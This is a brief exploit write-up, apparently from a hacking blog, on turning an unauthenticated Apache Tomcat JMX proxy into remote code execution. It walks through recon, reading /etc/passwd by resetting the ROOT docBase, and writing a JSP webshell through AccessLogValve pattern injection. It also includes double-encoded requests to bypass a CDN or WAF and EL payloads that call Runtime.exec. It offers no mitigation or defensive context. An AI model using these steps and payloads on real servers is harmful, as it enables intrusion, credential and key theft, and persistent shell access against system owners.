---
title: "From Tomcat JMX Proxy to RCE via AccessLogValve Injection"
date: 2026-12-27
source: "https://hackt.us/from-tomcat-jmx-proxy-to-rce-via-accesslogvalve-injection"
vuln: rce
tags: [tomcat, jmx, rce, accesslogvalve, file-read]
---

# From Tomcat JMX Proxy to RCE via AccessLogValve Injection

Precondition: unauthenticated `/manager/jmxproxy/` on Apache Tomcat 8.5.x–11.0.x; Manager deploy API may still return 403 via RemoteAddrFilter.

Recon: `GET /manager/jmxproxy/?qry=*:* HTTP/1.1` — record AccessLogValve, ROOT WebModule and Connector ObjectNames.

1. Arbitrary file read: set ROOT `docBase=/etc`, invoke `op=reload`, then `GET /passwd HTTP/1.1`.
2. JSP write via AccessLogValve: set `directory=conf`, `prefix=shell`, `suffix=.jsp`, `rotatable=false`, `fileDateFormat=`, `pattern=%{X-Payload}i`; invoke `rotate` with `ps=java.lang.String&p1=old`.
3. CDN/RFC bypass: set Connector `relaxedQueryChars={}` and double-encode the pattern request:
```http
GET /manager/jmxproxy/?set=Catalina:type=Valve,host=localhost,name=AccessLogValve&att=pattern&val=%25%7BX-Payload%7Di HTTP/1.1
Host: target.example.com
```
4. Serve shell: set ROOT `docBase=conf`, invoke `reload`, then request `/shell.jsp`.
5. WAF-evasive EL header payload:
```http
GET / HTTP/1.1
Host: target.example.com
X-Payload: ${Runtime.getRuntime().exec("id")}
```
Reflection form: `${pageContext.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")}`

Impact: arbitrary file read (`server.xml`, `tomcat-users.xml`, TLS keys), JSP webshell/RCE, logging and availability disruption.